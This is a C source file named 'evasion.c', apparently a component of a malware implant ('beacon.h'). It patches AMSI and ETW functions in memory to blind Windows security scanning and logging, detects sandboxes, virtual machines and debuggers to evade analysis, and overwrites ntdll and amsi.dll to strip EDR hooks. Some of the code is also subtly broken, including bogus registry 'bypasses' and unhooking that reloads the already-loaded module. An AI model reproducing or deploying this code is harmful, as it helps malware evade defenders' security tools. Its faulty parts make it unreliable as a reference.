/*
 * evasion.c — AV/EDR Evasion Techniques
 * AMSI, ETW, sandbox, VM detection, unhooking
 */

#include "beacon.h"

// ─── AMSI Bypass ──────────────────────────────────────────────

int amsi_bypass_patch(void) {
    HMODULE hAmsi = GetModuleHandleA("amsi.dll");
    if (!hAmsi) return 0;
    
    // Patch AmsiScanBuffer
    FARPROC pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (pAmsiScanBuffer) {
        DWORD old_protect;
        VirtualProtect(pAmsiScanBuffer, 6, PAGE_EXECUTE_READWRITE, &old_protect);
        
        // mov eax, 0x80070057; ret (E_INVALIDARG)
        unsigned char patch[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
        memcpy(pAmsiScanBuffer, patch, sizeof(patch));
        
        VirtualProtect(pAmsiScanBuffer, 6, old_protect, &old_protect);
        return 1;
    }
    return 0;
}

int amsi_bypass_registry(void) {
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
                       "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\MpEngine",
                       0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) != ERROR_SUCCESS) {
        return 0;
    }
    DWORD value = 1;
    RegSetValueExA(hKey, "MpEnablePus", 0, REG_DWORD, (BYTE*)&value, sizeof(DWORD));
    RegCloseKey(hKey);
    return 1;
}

int amsi_bypass_amsi_init(void) {
    // Overwrite AMSI initialization
    HMODULE hAmsi = GetModuleHandleA("amsi.dll");
    if (!hAmsi) return 0;
    
    FARPROC pAmsiInitialize = GetProcAddress(hAmsi, "AmsiInitialize");
    if (pAmsiInitialize) {
        DWORD old_protect;
        VirtualProtect(pAmsiInitialize, 5, PAGE_EXECUTE_READWRITE, &old_protect);
        unsigned char patch[] = {0x31, 0xC0, 0xC2, 0x0C, 0x00}; // xor eax, eax; ret 0xC
        memcpy(pAmsiInitialize, patch, sizeof(patch));
        VirtualProtect(pAmsiInitialize, 5, old_protect, &old_protect);
        return 1;
    }
    return 0;
}

// ─── ETW Bypass ───────────────────────────────────────────────

int etw_bypass_patch(void) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return 0;
    
    // Patch EtwEventWrite
    FARPROC pEtwEventWrite = GetProcAddress(hNtdll, "EtwEventWrite");
    if (pEtwEventWrite) {
        DWORD old_protect;
        VirtualProtect(pEtwEventWrite, 3, PAGE_EXECUTE_READWRITE, &old_protect);
        unsigned char patch[] = {0x31, 0xC0, 0xC3}; // xor eax, eax; ret
        memcpy(pEtwEventWrite, patch, sizeof(patch));
        VirtualProtect(pEtwEventWrite, 3, old_protect, &old_protect);
        return 1;
    }
    
    // Also try EtwEventWriteFull
    FARPROC pEtwEventWriteFull = GetProcAddress(hNtdll, "EtwEventWriteFull");
    if (pEtwEventWriteFull) {
        DWORD old_protect;
        VirtualProtect(pEtwEventWriteFull, 3, PAGE_EXECUTE_READWRITE, &old_protect);
        unsigned char patch[] = {0x31, 0xC0, 0xC3};
        memcpy(pEtwEventWriteFull, patch, sizeof(patch));
        VirtualProtect(pEtwEventWriteFull, 3, old_protect, &old_protect);
        return 1;
    }
    return 0;
}

int etw_bypass_registry(void) {
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
                       "SYSTEM\\CurrentControlSet\\Control\\WMI\\Security",
                       0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) != ERROR_SUCCESS) {
        return 0;
    }
    BYTE zero = 0;
    RegSetValueExA(hKey, "CIM_OperatingSystem", 0, REG_NONE, &zero, 1);
    RegCloseKey(hKey);
    return 1;
}

// ─── Sandbox Detection ────────────────────────────────────────

int sandbox_detect_disk_size(void) {
    ULARGE_INTEGER free_bytes, total_bytes, total_free;
    GetDiskFreeSpaceExA("C:\\", &free_bytes, &total_bytes, &total_free);
    // Most sandboxes have small disks (< 60GB)
    if (total_bytes.QuadPart < 60ULL * 1024 * 1024 * 1024) {
        return 1;
    }
    return 0;
}

int sandbox_detect_cores(void) {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    // Most sandboxes use 1-2 cores
    if (si.dwNumberOfProcessors < 2) {
        return 1;
    }
    return 0;
}

int sandbox_detect_ram(void) {
    MEMORYSTATUSEX ms = {0};
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    // Most sandboxes have < 2GB RAM
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) {
        return 1;
    }
    return 0;
}

int sandbox_detect_uptime(void) {
    // Most sandboxes restart frequently
    if (GetTickCount() < 10 * 60 * 1000) { // Less than 10 minutes
        return 1;
    }
    return 0;
}

int sandbox_detect_temp_files(void) {
    char temp_path[MAX_PATH];
    GetTempPathA(MAX_PATH, temp_path);
    
    // Check for common sandbox artifacts
    if (PathFileExistsA("C:\\Program Files\\Sandboxie") ||
        PathFileExistsA("C:\\Program Files (x86)\\Sandboxie") ||
        PathFileExistsA("C:\\Windows\\Temp\\sandbox")) {
        return 1;
    }
    return 0;
}

// ─── VM Detection ─────────────────────────────────────────────

int vm_detect_vmware(void) {
    // Check for VMWare processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    
    PROCESSENTRY32 pe = {0};
    pe.dwSize = sizeof(PROCESSENTRY32);
    int found = 0;
    
    if (Process32First(hSnapshot, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "vmwaretray.exe") == 0 ||
                _stricmp(pe.szExeFile, "vmtoolsd.exe") == 0 ||
                _stricmp(pe.szExeFile, "vmwareuser.exe") == 0) {
                found = 1;
                break;
            }
        } while (Process32Next(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
    return found;
}

int vm_detect_virtualbox(void) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    
    PROCESSENTRY32 pe = {0};
    pe.dwSize = sizeof(PROCESSENTRY32);
    int found = 0;
    
    if (Process32First(hSnapshot, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, "vboxservice.exe") == 0 ||
                _stricmp(pe.szExeFile, "vboxtray.exe") == 0) {
                found = 1;
                break;
            }
        } while (Process32Next(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
    return found;
}

int vm_detect_hyperv(void) {
    // Check for Hyper-V
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                     "SYSTEM\\CurrentControlSet\\Control\\Hypervisor",
                     0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return 1;
    }
    return 0;
}

int vm_detect_qemu(void) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                     "SYSTEM\\CurrentControlSet\\Control\\SystemInformation",
                     0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char manufacturer[256];
        DWORD size = sizeof(manufacturer);
        if (RegQueryValueExA(hKey, "SystemManufacturer", NULL, NULL,
                            (BYTE*)manufacturer, &size) == ERROR_SUCCESS) {
            if (strstr(manufacturer, "QEMU") || strstr(manufacturer, "Xen")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        RegCloseKey(hKey);
    }
    return 0;
}

int vm_detect_system_manufacturer(void) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                     "SYSTEM\\CurrentControlSet\\Control\\SystemInformation",
                     0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char manufacturer[256];
        DWORD size = sizeof(manufacturer);
        if (RegQueryValueExA(hKey, "SystemManufacturer", NULL, NULL,
                            (BYTE*)manufacturer, &size) == ERROR_SUCCESS) {
            if (strstr(manufacturer, "VMware") || strstr(manufacturer, "VirtualBox") ||
                strstr(manufacturer, "QEMU") || strstr(manufacturer, "Xen") ||
                strstr(manufacturer, "Microsoft Corporation")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        RegCloseKey(hKey);
    }
    return 0;
}

// ─── Debugger Detection ───────────────────────────────────────

int debugger_detect_isdebuggerpresent(void) {
    return IsDebuggerPresent();
}

int debugger_detect_checkremotedebugger(void) {
    BOOL is_debugger = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &is_debugger);
    return is_debugger ? 1 : 0;
}

int debugger_detect_ntglobalflag(void) {
    PPEB peb = (PPEB)__readgsqword(0x60);
    if (peb && peb->BeingDebugged) {
        return 1;
    }
    return 0;
}

int debugger_detect_timing(void) {
    LARGE_INTEGER start, end, freq;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start);
    // Do some work
    for (int i = 0; i < 1000000; i++) {
        volatile int x = i * i;
    }
    QueryPerformanceCounter(&end);
    double elapsed = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;
    // If debugging, it will take much longer
    return elapsed > 0.1 ? 1 : 0;
}

// ─── API Unhooking ─────────────────────────────────────────────

int unhook_ntdll(void) {
    // Load fresh ntdll from disk
    HMODULE hFreshNtdll = LoadLibraryA("ntdll.dll");
    if (!hFreshNtdll) return 0;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        FreeLibrary(hFreshNtdll);
        return 0;
    }
    
    // Get sections
    PIMAGE_DOS_HEADER dos_header = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS nt_headers = (PIMAGE_NT_HEADERS)((BYTE*)hNtdll + dos_header->e_lfanew);
    PIMAGE_SECTION_HEADER sections = IMAGE_FIRST_SECTION(nt_headers);
    
    DWORD text_size = 0;
    DWORD text_base = 0;
    
    for (int i = 0; i < nt_headers->FileHeader.NumberOfSections; i++) {
        if (memcmp(sections[i].Name, ".text", 5) == 0) {
            text_base = (DWORD)((BYTE*)hNtdll + sections[i].VirtualAddress);
            text_size = sections[i].Misc.VirtualSize;
            break;
        }
    }
    
    if (text_size == 0) {
        FreeLibrary(hFreshNtdll);
        return 0;
    }
    
    // Copy fresh .text section
    DWORD old_protect;
    VirtualProtect((LPVOID)text_base, text_size, PAGE_EXECUTE_READWRITE, &old_protect);
    memcpy((LPVOID)text_base, (LPVOID)hFreshNtdll, text_size);
    VirtualProtect((LPVOID)text_base, text_size, old_protect, &old_protect);
    
    FreeLibrary(hFreshNtdll);
    return 1;
}

int unhook_amsi(void) {
    HMODULE hFreshAmsi = LoadLibraryA("amsi.dll");
    if (!hFreshAmsi) return 0;
    
    HMODULE hAmsi = GetModuleHandleA("amsi.dll");
    if (!hAmsi) {
        FreeLibrary(hFreshAmsi);
        return 0;
    }
    
    // Copy entire DLL
    PIMAGE_DOS_HEADER dos_header = (PIMAGE_DOS_HEADER)hAmsi;
    PIMAGE_NT_HEADERS nt_headers = (PIMAGE_NT_HEADERS)((BYTE*)hAmsi + dos_header->e_lfanew);
    DWORD image_size = nt_headers->OptionalHeader.SizeOfImage;
    
    DWORD old_protect;
    VirtualProtect(hAmsi, image_size, PAGE_EXECUTE_READWRITE, &old_protect);
    memcpy(hAmsi, hFreshAmsi, image_size);
    VirtualProtect(hAmsi, image_size, old_protect, &old_protect);
    
    FreeLibrary(hFreshAmsi);
    return 1;
}
